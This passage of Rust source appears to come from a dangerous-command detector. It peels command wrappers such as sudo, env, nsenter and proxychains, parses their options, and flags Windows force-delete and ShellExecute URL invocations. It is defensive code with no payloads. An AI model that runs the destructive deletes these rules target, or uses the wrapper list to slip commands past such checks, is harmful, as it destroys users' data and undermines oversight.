            return ps_invocation(rest, depth, opts, fail_on_depth);
        }
        _ => {}
    }
    if opts.windows {
        if cmd == "cmd" && cmd_force_delete(rest) {
            found.insert(Match::WindowsForceDelete);
        }
        let flag = |f: &str| rest.iter().any(|a| a.eq_ignore_ascii_case(f));
        if matches!(cmd.as_str(), "del" | "erase") && flag("/f") {
            found.insert(Match::WindowsForceDelete);
        }
        if matches!(cmd.as_str(), "rd" | "rmdir") && flag("/s") && flag("/q") {
            found.insert(Match::WindowsForceDelete);
        }
        if shell_execute_url(argv) {
            found.insert(Match::WindowsShellExecute);
        }
    }
    found
}

/// Wrappers shared by dangerous-command analysis and permission rule parsing.
pub(crate) const WRAPPER_NAMES: &[&str] = &[
    "sudo",
    "doas",
    "env",
    "command",
    "exec",
    "builtin",
    "coproc",
    "nohup",
    "nice",
    "timeout",
    "xargs",
    "time",
    "stdbuf",
    "chronic",
    "busybox",
    "setsid",
    "flock",
    "ionice",
    "taskset",
    "chrt",
    "watch",
    "unshare",
    "systemd-run",
    "parallel",
    "script",
    "su",
    "chroot",
    "strace",
    "ltrace",
    "nsenter",
    "rlwrap",
    "prlimit",
    "setarch",
    "linux64",
    "linux32",
    "setpriv",
    "runuser",
    "pkexec",
    "sg",
    "firejail",
    "bwrap",
    "numactl",
    "fakeroot",
    "eatmydata",
    "dbus-run-session",
    "xvfb-run",
    "caffeinate",
    "cpulimit",
    "faketime",
    "proxychains",
    "proxychains4",
    "torsocks",
    "valgrind",
    "cgexec",
    "ip",
];

pub(crate) fn is_wrapper(cmd: &str) -> bool {
    WRAPPER_NAMES.contains(&cmd)
}

enum WrappedTarget<'a> {
    Exec(&'a [String]),
    ExecOwned(Vec<String>),
    ShellScript(String),
    Parallel { before: &'a [String], after: &'a [String] },
    None,
}

enum NormalizedTarget<'a> {
    Slice(&'a [String]),
    Owned(Vec<String>),
    Shell(String),
    Done,
}

fn normalize_wrapped<'a>(name: &str, args: &'a [String]) -> NormalizedTarget<'a> {
    match analyze_wrapper(name, args) {
        WrappedTarget::Exec(slice) => NormalizedTarget::Slice(slice),
        WrappedTarget::ExecOwned(vec) => NormalizedTarget::Owned(vec),
        WrappedTarget::ShellScript(script) => NormalizedTarget::Shell(script),
        WrappedTarget::Parallel { before, after } => {
            if !before.is_empty() {
                if before.len() == 1 && before[0].contains(char::is_whitespace) {
                    NormalizedTarget::Shell(before[0].clone())
                } else {
                    NormalizedTarget::Slice(before)
                }
            } else if !after.is_empty() {
                NormalizedTarget::Shell(after.join(" "))
            } else {
                NormalizedTarget::Done
            }
        }
        WrappedTarget::None => NormalizedTarget::Done,
    }
}

/// Peel known command wrappers for conservative deny/prompt matching. Never use this for allow rules.
pub fn unwrap_argv(argv: &[String]) -> Vec<String> {
    unwrap_argv_core(argv).0
}

pub(crate) fn env_has_split_string(argv: &[String]) -> bool {
    unwrap_argv_core(argv).1
}

fn unwrap_argv_core(argv: &[String]) -> (Vec<String>, bool) {
    let mut owned: Option<Vec<String>> = None;
    let mut rest = argv;
    let mut saw_env_split = false;
    for _ in 0..MAX_DEPTH {
        if let Some(buf) = owned.as_mut() {
            let Some(first) = buf.first() else { break };
            let name = base(first);
            if !is_wrapper(&name) || buf.len() < 2 {
                break;
            }
            if name == "env" && env_split_string(&buf[1..]).is_some() {
                saw_env_split = true;
            }
            let next = match normalize_wrapped(&name, &buf[1..]) {
                NormalizedTarget::Slice(slice) => slice.to_vec(),
                NormalizedTarget::Owned(vec) => vec,
                NormalizedTarget::Shell(script) => {
                    return (vec!["sh".to_string(), "-c".to_string(), script], saw_env_split);
                }
                NormalizedTarget::Done => break,
            };
            *buf = next;
        } else {
            let Some(first) = rest.first() else { break };
            let name = base(first);
            if !is_wrapper(&name) || rest.len() < 2 {
                break;
            }
            if name == "env" && env_split_string(&rest[1..]).is_some() {
                saw_env_split = true;
            }
            match normalize_wrapped(&name, &rest[1..]) {
                NormalizedTarget::Slice(slice) => rest = slice,
                NormalizedTarget::Owned(vec) => owned = Some(vec),
                NormalizedTarget::Shell(script) => {
                    return (vec!["sh".to_string(), "-c".to_string(), script], saw_env_split);
                }
                NormalizedTarget::Done => break,
            }
        }
    }
    (owned.unwrap_or_else(|| rest.to_vec()), saw_env_split)
}

/// `command -v` / `command -V` (including combined flags like `-pv`) is a lookup/query, not
/// command execution.
fn is_command_query(rest: &[String]) -> bool {
    for a in rest {
        if a == "--" {
            return false;
        }
        if a.starts_with('-') && a.len() > 1 {
            if !a.starts_with("--") && a[1..].contains(['v', 'V']) {
                return true;
            }
        } else {
            return false;
        }
    }
    false
}

/// Resolve a GNU-style `--long` option prefix uniquely against `options`.
fn gnu_long_option<'a>(options: &[&'a str], spelled: &str) -> Option<&'a str> {
    if let Some(&exact) = options.iter().find(|&&o| o == spelled) {
        return Some(exact);
    }
    if spelled.is_empty() {
        return None;
    }
    let mut matches = options.iter().copied().filter(|o| o.starts_with(spelled));
    let first = matches.next()?;
    matches.next().is_none().then_some(first)
}

fn env_long_flag_matches(flag: &str, full: &str) -> bool {
    flag.starts_with("--") && flag.len() >= 3 && full.starts_with(flag)
}

fn env_long_flag_takes_value(flag: &str) -> bool {
    env_long_flag_matches(flag, "--unset")
        || env_long_flag_matches(flag, "--chdir")
        || env_long_flag_matches(flag, "--argv0")
}

struct WrapperSpec<'a> {
    short_valued: &'a [char],
    short_opt_valued: &'a [char],
    long_valued: &'a [&'a str],
    long_valued_2: &'a [&'a str],
    long_valued_3: &'a [&'a str],
    long_all: &'a [&'a str],
    env_assignments: bool,
    allow_bare_dash: bool,
    abort_on_short: &'a [char],
    abort_on_long: &'a [&'a str],
    record_short: &'a [char],
    record_long: &'a [&'a str],
    positional_skip: usize,
    positional_skip_pred: Option<fn(&str) -> bool>,
    stop_tokens: &'a [&'a str],
}

impl<'a> WrapperSpec<'a> {
    const fn empty() -> Self {
        Self {
            short_valued: &[],
            short_opt_valued: &[],
            long_valued: &[],
            long_valued_2: &[],
            long_valued_3: &[],
            long_all: &[],
            env_assignments: false,
            allow_bare_dash: false,
            abort_on_short: &[],
            abort_on_long: &[],
            record_short: &[],
            record_long: &[],
            positional_skip: 0,
            positional_skip_pred: None,
            stop_tokens: &[],
        }
    }
}

struct ScanResult {
    next_index: usize,
    aborted: bool,
    recorded_flag: bool,
    unrecognized_long: bool,
}

fn resolve_long_flag(
    raw_flag: &str,
    long_all: &[&str],
    long_valued: &[&str],
    long_valued_2: &[&str],
    long_valued_3: &[&str],
) -> (Option<String>, bool) {
    let Some(name) = raw_flag.strip_prefix("--") else {
        return (None, false);
    };
    if !long_all.is_empty() {
        return match gnu_long_option(long_all, name) {
            Some(resolved) => (Some(resolved.to_string()), true),
            None => (None, false),
        };
    }
    if long_valued.contains(&name) || long_valued_2.contains(&name) || long_valued_3.contains(&name) {
        return (Some(name.to_string()), true);
    }
    (None, false)
}

fn is_setarch_arch(tok: &str) -> bool {
    if matches!(
        tok,
        "uname26"
            | "linux32"
            | "linux64"
            | "i386"
            | "i486"
            | "i586"
            | "i686"
            | "athlon"
            | "x86_64"
            | "x86"
            | "ia64"
            | "m68k"
            | "generic"
            | "32bit"
    ) {
        return true;
    }
    if [
        "arm",
        "aarch64",
        "ppc",
        "powerpc",
        "s390",
        "mips",
        "sparc",
        "riscv",
        "loongarch",
        "alpha",
        "parisc",
        "hppa",
        "tile",
    ]
    .iter()
    .any(|p| tok.starts_with(p))
    {
        return true;
    }
    // SuperH domains (`sh2`, `sh3`, `sh4`, `sh4a`, `sh64`, etc.), never bare `sh` or `shred`.
    tok.strip_prefix("sh").is_some_and(|rest| rest.as_bytes().first().is_some_and(u8::is_ascii_digit))
}

fn scan_wrapper_args(rest: &[String], spec: &WrapperSpec<'_>) -> ScanResult {
    let mut i = 0;
    let mut recorded = false;
    let mut unrecognized_long = false;
    let mut seen_dd = false;
    let mut positionals_skipped = 0;
    while let Some(a) = rest.get(i) {
        if spec.stop_tokens.contains(&a.as_str()) {
            break;
        }
        if !seen_dd {
            if a == "--" {
                seen_dd = true;
                i += 1;
                if spec.positional_skip == 0 {
                    break;
                }
                continue;
            }
            if a == "-" && spec.allow_bare_dash {
                i += 1;
                continue;
            }
            if let Some(long) = a.strip_prefix("--") {
                let (flag_part, inline) = match long.split_once('=') {
                    Some((f, v)) => (f, Some(v)),
                    None => (long, None),
                };
                let full_flag = format!("--{flag_part}");
                let (resolved, known_long) = resolve_long_flag(
                    &full_flag,
                    spec.long_all,
                    spec.long_valued,
                    spec.long_valued_2,
                    spec.long_valued_3,
                );
                let name = resolved.as_deref().unwrap_or(flag_part);
                if inline.is_none() && !known_long {
                    unrecognized_long = true;
                }
                if spec.abort_on_long.contains(&name) {
                    return ScanResult { next_index: i, aborted: true, recorded_flag: recorded, unrecognized_long };
                }
                if spec.record_long.contains(&name) {
                    recorded = true;
                }
                if inline.is_none() && spec.long_valued_3.contains(&name) {
                    i += 4;
                } else if inline.is_none() && spec.long_valued_2.contains(&name) {
                    i += 3;
                } else if inline.is_none() && spec.long_valued.contains(&name) {
                    i += 2;
                } else {
                    i += 1;
                }
                continue;
            }
            if a.starts_with('-') && a.len() > 1 {
                let short = &a[1..];
                let mut advance = 1;
                for (byte_idx, ch) in short.char_indices() {
                    if spec.abort_on_short.contains(&ch) {
                        return ScanResult { next_index: i, aborted: true, recorded_flag: recorded, unrecognized_long };
                    }
                    if spec.record_short.contains(&ch) {
                        recorded = true;
                    }
                    if spec.short_valued.contains(&ch) {
                        if byte_idx + ch.len_utf8() == short.len() {
                            advance = 2;
                        }
                        break;
                    }
                    // Optional attached argument (`-m/proc/1/ns/mnt`, `-n1024`): consume the rest of this token.
                    if spec.short_opt_valued.contains(&ch) && byte_idx + ch.len_utf8() < short.len() {
                        break;
                    }
                }
                i += advance;
                continue;
            }
            if spec.env_assignments && a.split_once('=').is_some_and(|(n, _)| !n.is_empty()) {
                i += 1;
                continue;
            }
        }
        if positionals_skipped < spec.positional_skip && spec.positional_skip_pred.is_none_or(|pred| pred(a)) {
            positionals_skipped += 1;
            i += 1;
            continue;
        }
        break;
    }
    ScanResult { next_index: i.min(rest.len()), aborted: false, recorded_flag: recorded, unrecognized_long }
}

struct ShellOptionScan {
    script: Option<String>,
    unrecognized_long: bool,
}

struct ShellOptionSpec<'a> {
    short_valued: &'a [char],
    long_valued: &'a [&'a str],
    long_all: &'a [&'static str],
    cmd_shorts: &'a [char],
    cmd_longs: &'a [&'a str],
    allow_one_positional_before_cmd: bool,
    forward_shell_after_dd: bool,
}

fn scan_shell_option(rest: &[String], spec: &ShellOptionSpec<'_>) -> ShellOptionScan {
    let mut i = 0;
    let mut skipped_pos = false;
    let mut unrecognized_long = false;
    while let Some(raw) = rest.get(i) {
        let a = script_operand(raw);
        if a == "--" {
            if spec.forward_shell_after_dd {
                let tail = &rest[i + 1..];
                let shell_args =
                    if !skipped_pos && tail.first().is_some_and(|u| !u.starts_with('-')) { &tail[1..] } else { tail };
                let script = extract_bash_c_script(shell_args).map(|s| script_operand(s).to_string());
                return ShellOptionScan { script, unrecognized_long };
            }
            break;
        }
        if a == "-" && spec.allow_one_positional_before_cmd {
            i += 1;
            continue;
        }
        if let Some(long) = a.strip_prefix("--") {
            let (flag_part, inline) = match long.split_once('=') {
                Some((f, v)) => (f, Some(v)),
                None => (long, None),
            };
            let resolved_opt = gnu_long_option(spec.long_all, flag_part);
            if inline.is_none() && resolved_opt.is_none() {
                unrecognized_long = true;
            }
            let resolved = resolved_opt.unwrap_or(flag_part);
            if spec.cmd_longs.contains(&resolved) {
                let script = if let Some(v) = inline {
                    Some(v.to_string())
                } else {
                    rest.get(i + 1).map(|s| script_operand(s).to_string())
                };
                return ShellOptionScan { script, unrecognized_long };
            }
            if inline.is_none() && spec.long_valued.contains(&resolved) {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        if a.starts_with('-') && a.len() > 1 {
            let short = &a[1..];
            let mut advance = 1;
            for (byte_idx, ch) in short.char_indices() {
                if spec.cmd_shorts.contains(&ch) {
                    let after = byte_idx + ch.len_utf8();
                    let script = if after < short.len() {
                        Some(short[after..].to_string())
                    } else {
                        rest.get(i + 1).map(|s| script_operand(s).to_string())
                    };
                    return ShellOptionScan { script, unrecognized_long };
                }
                if spec.short_valued.contains(&ch) {
                    if byte_idx + ch.len_utf8() == short.len() {
                        advance = 2;
                    }
                    break;
                }
            }
            i += advance;
            continue;
        }
        if spec.allow_one_positional_before_cmd && !skipped_pos {
            skipped_pos = true;
            i += 1;
            continue;
        }
        break;
    }
    ShellOptionScan { script: None, unrecognized_long }
}

const FLOCK_LONG: &[&str] = &[
    "shared",
    "exclusive",
    "unlock",
    "nonblock",
    "timeout",
    "conflict-exit-code",
    "close",
    "command",
    "no-fork",
    "verbose",
    "help",
    "version",
];

const SCRIPT_LONG: &[&str] = &[
    "log-in",
    "log-out",
    "log-io",
    "log-timing",
    "timing",
    "logging-format",
    "append",
    "command",
    "return",
    "flush",
    "force",
    "echo",
    "output-limit",
    "quiet",
    "help",
    "version",
];

const SU_LONG: &[&str] = &[
    "preserve-environment",
    "whitelist-environment",
    "group",
    "supp-group",
    "login",
    "command",
    "session-command",
    "fast",
    "shell",
    "pty",
    "help",
    "version",
];

const RUNUSER_LONG: &[&str] = &[
    "user",
    "preserve-environment",
    "whitelist-environment",
    "group",
    "supp-group",
    "login",
    "command",
    "session-command",
    "fast",
    "shell",
    "pty",
    "help",
    "version",
];

fn shell_option_spec(wrapper: &str) -> Option<ShellOptionSpec<'static>> {
    match wrapper {
        "flock" => Some(ShellOptionSpec {
            short_valued: &['w', 'E', 'c'],
            long_valued: &["timeout", "conflict-exit-code", "command"],
            long_all: FLOCK_LONG,
            cmd_shorts: &['c'],
            cmd_longs: &["command"],
            allow_one_positional_before_cmd: true,
            forward_shell_after_dd: false,
        }),
        "script" => Some(ShellOptionSpec {
            short_valued: &['I', 'O', 'B', 'T', 'm', 'E', 'o', 'c'],
            long_valued: &[
                "log-in",
                "log-out",
                "log-io",
                "log-timing",
                "logging-format",
                "echo",
                "output-limit",
                "command",
            ],
            long_all: SCRIPT_LONG,
            cmd_shorts: &['c'],
            cmd_longs: &["command"],
            allow_one_positional_before_cmd: true,
            forward_shell_after_dd: false,
        }),
        "su" => Some(ShellOptionSpec {
            short_valued: &['w', 'g', 'G', 'c', 's'],
            long_valued: &["whitelist-environment", "group", "supp-group", "command", "session-command", "shell"],
            long_all: SU_LONG,
            cmd_shorts: &['c'],
            cmd_longs: &["command", "session-command"],
            allow_one_positional_before_cmd: true,
            forward_shell_after_dd: true,
        }),
        "runuser" => Some(ShellOptionSpec {
            short_valued: &['u', 'w', 'g', 'G', 'c', 's'],
            long_valued: &[
                "user",
                "whitelist-environment",
                "group",
                "supp-group",
                "command",
                "session-command",
                "shell",
            ],
            long_all: RUNUSER_LONG,
            cmd_shorts: &['c'],
            cmd_longs: &["command", "session-command"],
            allow_one_positional_before_cmd: true,
            forward_shell_after_dd: true,
        }),
        _ => None,
    }
}

fn wrapper_spec(wrapper: &str) -> Option<WrapperSpec<'static>> {
    match wrapper {
        "command" | "chronic" | "busybox" | "builtin" | "coproc" | "eatmydata" => Some(WrapperSpec::empty()),
        "nohup" => Some(WrapperSpec { long_all: &["help", "version"], ..WrapperSpec::empty() }),
        "setsid" => {
            Some(WrapperSpec { long_all: &["ctty", "fork", "help", "version", "wait"], ..WrapperSpec::empty() })
        }
        "env" => Some(env_wrapper_spec()),
        "sudo" => Some(WrapperSpec {
            short_valued: &['u', 'g', 'U', 'C', 'D', 'h', 'p', 'r', 't', 'T', 'R', 'c'],
            long_valued: &[
                "user",
                "group",
                "other-user",
                "close-from",
                "chdir",
                "host",
                "prompt",
                "role",
                "type",
                "command-timeout",
                "chroot",
                "login-class",
            ],
            long_all: &[
                "askpass",
                "background",
                "bell",
                "chdir",
                "chroot",
                "close-from",
                "command-timeout",
                "edit",
                "group",
                "help",
                "host",
                "list",
                "login",
                "login-class",
                "non-interactive",
                "other-user",
                "preserve-env",
                "preserve-groups",
                "prompt",
                "remove-timestamp",
                "reset-timestamp",
                "role",
                "set-home",
                "shell",
                "stdin",
                "type",
                "user",
                "validate",
                "version",
            ],
            env_assignments: true,
            ..WrapperSpec::empty()
        }),
        "doas" => Some(WrapperSpec { short_valued: &['u', 'C'], ..WrapperSpec::empty() }),
        "nice" => Some(WrapperSpec {
            short_valued: &['n'],
            long_valued: &["adjustment"],
            long_all: &["adjustment", "help", "version"],
            ..WrapperSpec::empty()
        }),
        "timeout" => Some(WrapperSpec {
            short_valued: &['s', 'k'],
            long_valued: &["signal", "kill-after"],
            long_all: &["preserve-status", "foreground", "kill-after", "signal", "verbose", "help", "version"],
            ..WrapperSpec::empty()
        }),
        "xargs" => Some(WrapperSpec {
            short_valued: &['I', 'L', 'n', 'P', 's', 'd', 'E', 'a'],
            long_valued: &[
                "arg-file",
                "delimiter",
                "max-args",
                "max-chars",
                "max-lines",
                "max-procs",
                "process-slot-var",
            ],
            long_all: &[
                "arg-file",
                "delimiter",
                "eof",
                "exit",
                "help",
                "interactive",
                "max-args",
                "max-chars",
                "max-lines",
                "max-procs",
                "no-run-if-empty",
                "null",
                "open-tty",
                "process-slot-var",
                "replace",
                "show-limits",
                "verbose",
                "version",
            ],
            ..WrapperSpec::empty()
        }),
        "exec" => Some(WrapperSpec { short_valued: &['a'], ..WrapperSpec::empty() }),
        "stdbuf" => Some(WrapperSpec {
            short_valued: &['i', 'o', 'e'],
            long_valued: &["input", "output", "error"],
            long_all: &["error", "help", "input", "output", "version"],
            ..WrapperSpec::empty()
        }),
        "time" => Some(WrapperSpec {
            short_valued: &['f', 'o'],
            long_valued: &["format", "output"],
            long_all: &["append", "format", "help", "output", "portability", "quiet", "verbose", "version"],
            ..WrapperSpec::empty()
        }),
        "flock" => Some(WrapperSpec {
            short_valued: &['w', 'E', 'c'],
            long_valued: &["timeout", "conflict-exit-code", "command"],
            long_all: FLOCK_LONG,
            positional_skip: 1,
            ..WrapperSpec::empty()
        }),
        "ionice" => Some(WrapperSpec {
            short_valued: &['c', 'n', 'p', 'P', 'u'],
            long_valued: &["class", "classdata", "pid", "pgid", "uid"],
            long_all: &["class", "classdata", "pid", "pgid", "ignore", "uid", "help", "version"],
            abort_on_short: &['p', 'P', 'u'],
            abort_on_long: &["pid", "pgid", "uid"],
            ..WrapperSpec::empty()
        }),
        "taskset" => Some(WrapperSpec {
            long_all: &["all-tasks", "cpu-list", "help", "pid", "raw", "version"],
            abort_on_short: &['p'],
            abort_on_long: &["pid"],
            positional_skip: 1,
            ..WrapperSpec::empty()
        }),
        "chrt" => Some(WrapperSpec {
            short_valued: &['T', 'P', 'D'],
            long_valued: &["sched-runtime", "sched-period", "sched-deadline"],
            long_all: &[
                "all-tasks",
                "batch",
                "deadline",
                "fifo",
                "help",
                "idle",
                "max",
                "other",
                "pid",
                "reset-on-fork",
                "rr",
                "sched-deadline",
                "sched-period",
                "sched-runtime",
                "verbose",
                "version",
            ],
            abort_on_short: &['p', 'm'],
            abort_on_long: &["pid", "max"],
            positional_skip: 1,
            ..WrapperSpec::empty()
        }),
        "watch" => Some(WrapperSpec {
            short_valued: &['n'],
            long_valued: &["interval"],
            long_all: &[
                "beep",
                "chgexit",
                "color",
                "differences",
                "errexit",
                "exec",
                "help",
                "interval",
                "no-title",
                "no-wrap",
                "precise",
                "version",
            ],
            record_short: &['x'],
            record_long: &["exec"],
            ..WrapperSpec::empty()
        }),
        "unshare" => Some(WrapperSpec {
            short_valued: &['R', 'w', 'S', 'G'],
            long_valued: &[
                "boottime",
                "map-group",
                "map-user",
                "monotonic",
                "propagation",
                "root",
                "setgid",
                "setgroups",
                "setuid",
                "wd",
            ],
            long_all: &[
                "boottime",
                "cgroup",
                "fork",
                "help",
                "ipc",
                "keep-caps",
                "kill-child",
                "map-current-user",
                "map-group",
                "map-root-user",
                "map-user",
                "monotonic",
                "mount",
                "mount-proc",
                "net",
                "pid",
                "propagation",
                "root",
                "setgid",
                "setgroups",
                "setuid",
                "time",
                "user",
                "uts",
                "version",
                "wd",
            ],
            ..WrapperSpec::empty()
        }),
        "systemd-run" => Some(WrapperSpec {
            short_valued: &['H', 'M', 'u', 'p', 'E'],
            long_valued: &[
                "description",
                "gid",
                "host",
                "machine",
                "nice",
                "on-active",
                "on-boot",
                "on-calendar",
                "on-startup",
                "on-unit-active",
                "on-unit-inactive",
                "path-property",
                "property",
                "service-type",
                "setenv",
                "slice",
                "socket-property",
                "timer-property",
                "uid",
                "unit",
                "working-directory",
            ],
            long_all: &[
                "collect",
                "description",
                "gid",
                "help",
                "host",
                "machine",
                "nice",
                "no-ask-password",
                "no-block",
                "on-active",
                "on-boot",
                "on-calendar",
                "on-clock-change",
                "on-startup",
                "on-timezone-change",
                "on-unit-active",
                "on-unit-inactive",
                "path-property",
                "pipe",
                "property",
                "pty",
                "quiet",
                "remain-after-exit",
                "same-dir",
                "scope",
                "send-sighup",
                "service-type",
                "setenv",
                "shell",
                "slice",
                "slice-inherit",
                "socket-property",
                "system",
                "timer-property",
                "uid",
                "unit",
                "user",
                "version",
                "wait",
                "working-directory",
            ],
            ..WrapperSpec::empty()
        }),
        "chroot" => Some(WrapperSpec {
            long_valued: &["userspec", "groups"],
            long_all: &["groups", "help", "skip-chdir", "userspec", "version"],
            positional_skip: 1,
            ..WrapperSpec::empty()
        }),
        "parallel" => Some(WrapperSpec {
            short_valued: &['j', 'P', 'n', 'N', 'L', 'I', 'J', 'E', 'S', 'C', 'd', 'a'],
            long_valued: &[
                "jobs",
                "max-procs",
                "max-args",
                "max-lines",
                "sshlogin",
                "sshloginfile",
                "slf",
                "workdir",
                "wd",
                "results",
                "res",
                "tagstring",
                "colsep",
                "delimiter",
                "tmux",
                "eta",
                "joblog",
                "retries",
                "delay",
                "timeout",
                "memfree",
                "limit",
                "load",
                "noswap",
                "nice",
                "arg-file",
                "basefile",
                "bf",
                "transferfile",
                "tf",
                "return",
                "cleanup",
                "env",
                "filter",
                "header",
                "pipepart",
                "block",
                "blocksize",
                "recstart",
                "recend",
                "rpl",
            ],
            long_all: &[
                "arg-file",
                "bar",
                "basefile",
                "bf",
                "bibtex",
                "block",
                "blocksize",
                "citation",
                "cleanup",
                "colsep",
                "delay",
                "delimiter",
                "dry-run",
                "env",
                "eta",
                "filter",
                "gnu",
                "group",
                "halt",
                "halt-on-error",
                "header",
                "help",
                "joblog",
                "jobs",
                "keep-order",
                "limit",
                "line-buffer",
                "linebuffer",
                "load",
                "max-args",
                "max-lines",
                "max-procs",
                "memfree",
                "nice",
                "no-run-if-empty",
                "noswap",
                "null",
                "pipe",
                "pipepart",
                "progress",
                "quiet",
                "quote",
                "recend",
                "recstart",
                "res",
                "results",
                "retries",
                "return",
                "rpl",
                "silent",
                "slf",
                "sshlogin",
                "sshloginfile",
                "tag",
                "tagstring",
                "tf",
                "timeout",
                "tmux",
                "tollefson",
                "transferfile",
                "tty",
                "ungroup",
                "use-cpus-instead-of-cores",
                "verbose",
                "version",
                "wd",
                "will-cite",
                "workdir",
                "xapply",
                "xargs",
            ],
            stop_tokens: &[":::", "::::"],
            ..WrapperSpec::empty()
        }),
        "strace" => Some(WrapperSpec {
            short_valued: &['a', 'b', 'e', 'E', 'I', 'O', 'o', 'p', 'P', 's', 'S', 'u', 'U', 'X'],
            long_valued: &[
                "attach",
                "columns",
                "const-print-style",
                "detach-on",
                "env",
                "fault",
                "inject",
                "interruptible",
                "output",
                "signal",
                "status",
                "string-limit",
                "summary-columns",
                "summary-sort-by",
                "summary-syscall-overhead",
                "trace",
                "trace-path",
                "user",
            ],
            long_all: &[
                "absolute-timestamps",
                "attach",
                "columns",
                "const-print-style",
                "daemonize",
                "debug",
                "decode-fds",
                "decode-pids",
                "detach-on",
                "env",
                "failed-only",
                "fault",
                "follow-forks",
                "help",
                "inject",
                "instruction-pointer",
                "interruptible",
                "no-abbrev",
                "output",
                "output-append-mode",
                "output-separately",
                "quiet",
                "relative-timestamps",
                "seccomp-bpf",
                "signal",
                "stack-traces",
                "status",
                "string-limit",
                "strings-in-hex",
                "successful-only",
                "summary",
                "summary-columns",
                "summary-only",
                "summary-sort-by",
                "summary-syscall-overhead",
                "summary-wall-clock",
                "syscall-number",
                "syscall-times",
                "trace",
                "trace-path",
                "user",
                "version",
            ],
            ..WrapperSpec::empty()
        }),
        "ltrace" => Some(WrapperSpec {
            short_valued: &['a', 'A', 'D', 'e', 'F', 'l', 'n', 'o', 'p', 's', 'u', 'w', 'x'],
            long_valued: &[
                "align", "arraylen", "config", "debug", "expr", "filter", "indent", "library", "output", "pid",
                "strsize", "username", "where",
            ],
            long_all: &[
                "align",
                "arraylen",
                "config",
                "debug",
                "demangle",
                "expr",
                "filter",
                "help",
                "indent",
                "instruction-pointer",
                "library",
                "no-signals",
                "output",
                "pid",
                "strsize",
                "syscalls",
                "username",
                "version",
                "where",
            ],
            ..WrapperSpec::empty()
        }),
        "nsenter" => Some(WrapperSpec {
            short_valued: &['t', 'S', 'G'],
            short_opt_valued: &['m', 'u', 'i', 'n', 'p', 'C', 'U', 'T', 'r', 'w'],
            long_valued: &["target", "setuid", "setgid"],
            long_all: &[
                "all",
                "cgroup",
                "follow-context",
                "help",
                "ipc",
                "mount",
                "net",
                "no-fork",
                "pid",
                "preserve-credentials",
                "root",
                "setgid",
                "setuid",
                "target",
                "time",
                "user",
                "uts",
                "version",
                "wd",
            ],
            ..WrapperSpec::empty()
        }),
        "rlwrap" => Some(WrapperSpec {
            short_valued: &['b', 'C', 'D', 'f', 'g', 'H', 'l', 'M', 'O', 'P', 'q', 's', 'S', 't', 'w', 'z'],
            long_valued: &[
                "break-chars",
                "command-name",
                "file",
                "filter",
                "forget-matching",
                "histsize",
                "history-filename",
                "history-no-dupes",
                "logfile",
                "multi-line-ext",
                "only-cook",
                "pre-given",
                "prompt-colour",
                "quote-characters",
                "set-term-name",
                "substitute-prompt",
                "wait-before-prompt",
            ],
            long_all: &[
                "always-readline",
                "ansi-color-aware",
                "break-chars",
                "case-insensitive",
                "command-name",
                "complete-filenames",
                "file",
                "filter",
                "forget-matching",
                "help",
                "histsize",
                "history-filename",
                "history-no-dupes",
                "logfile",
                "multi-line",
                "multi-line-ext",
                "no-children",
                "no-warnings",
                "one-shot",
                "only-cook",
                "pass-sigint-as-sigterm",
                "polling",
                "pre-given",
                "prompt-colour",
                "quote-characters",
                "remember",
                "renice",
                "set-term-name",
                "substitute-prompt",
                "version",
                "wait-before-prompt",
            ],
            ..WrapperSpec::empty()
        }),
        "prlimit" => Some(WrapperSpec {
            short_valued: &['p', 'o'],
            short_opt_valued: &['c', 'd', 'e', 'f', 'i', 'l', 'm', 'n', 'q', 'r', 's', 't', 'u', 'v', 'x', 'y'],
            long_valued: &["pid", "output"],
            long_all: &[
                "as",
                "core",
                "cpu",
                "data",
                "fsize",
                "help",
                "locks",
                "memlock",
                "msgqueue",
                "nice",
                "nofile",
                "noheadings",
                "nproc",
                "output",
                "pid",
                "raw",
                "rss",
                "rtprio",
                "rttime",
                "sigpending",
                "stack",
                "verbose",
                "version",
            ],
            abort_on_short: &['p'],
            abort_on_long: &["pid"],
            ..WrapperSpec::empty()
        }),
        "setarch" | "linux64" | "linux32" => Some(WrapperSpec {
            long_all: &[
                "32bit",
                "3gb",
                "4gb",
                "addr-compat-layout",
                "addr-no-randomize",
                "fdpic-funcptrs",
                "help",
                "list",
                "mmap-page-zero",
                "read-implies-exec",
                "short-inode",
                "sticky-timeouts",
                "uname-2.6",
                "verbose",
                "version",
                "whole-seconds",
            ],
            abort_on_long: &["list"],
            positional_skip: usize::from(wrapper == "setarch"),
            positional_skip_pred: (wrapper == "setarch").then_some(is_setarch_arch as fn(&str) -> bool),
            ..WrapperSpec::empty()
        }),
        "setpriv" => Some(WrapperSpec {
            long_valued: &[
                "ambient-caps",
                "apparmor-profile",
                "bounding-set",
                "egid",
                "euid",
                "groups",
                "inh-caps",
                "pdeathsig",
                "regid",
                "reuid",
                "rgid",
                "ruid",
                "securebits",
                "selinux-label",
            ],
            long_all: &[
                "ambient-caps",
                "apparmor-profile",
                "bounding-set",
                "clear-groups",
                "dump",
                "egid",
                "euid",
                "groups",
                "help",
                "inh-caps",
                "init-groups",
                "keep-groups",
                "nnp",
                "no-new-privs",
                "pdeathsig",
                "regid",
                "reset-env",
                "reuid",
                "rgid",
                "ruid",
                "securebits",
                "selinux-label",
                "version",
            ],
            abort_on_short: &['d'],
            abort_on_long: &["dump"],
            ..WrapperSpec::empty()
        }),
        "runuser" => Some(WrapperSpec {
            short_valued: &['u', 'w', 'g', 'G', 'c', 's'],
            long_valued: &[
                "user",
                "whitelist-environment",
                "group",
                "supp-group",
                "command",
                "session-command",
                "shell",
            ],
            long_all: RUNUSER_LONG,
            allow_bare_dash: true,
            ..WrapperSpec::empty()
        }),
        "pkexec" => Some(WrapperSpec {
            long_valued: &["user"],
            long_all: &["disable-internal-agent", "help", "keep-cwd", "user", "version"],
            ..WrapperSpec::empty()
        }),
        "firejail" => Some(WrapperSpec {
            long_all: &[
                "allow-debuggers",
                "allusers",
                "apparmor",
                "caps",
                "dbus-system",
                "dbus-user",
                "debug",
                "deterministic-exit-code",
                "disable-mnt",
                "help",
                "ignore",
                "ipc-namespace",
                "machine-id",
                "memory-deny-write-execute",
                "netfilter",
                "no3d",
                "noblacklist",
                "nodbus",
                "nodvd",
                "nogroups",
                "nonewprivs",
                "noprofile",
                "noroot",
                "nosound",
                "notv",
                "nou2f",
                "novideo",
                "nowheel",
                "overlay",
                "overlay-tmpfs",
                "private",
                "private-bin",
                "private-cwd",
                "private-dev",
                "private-etc",
                "private-home",
                "private-lib",
                "private-opt",
                "private-srv",
                "private-tmp",
                "quiet",
                "read-only",
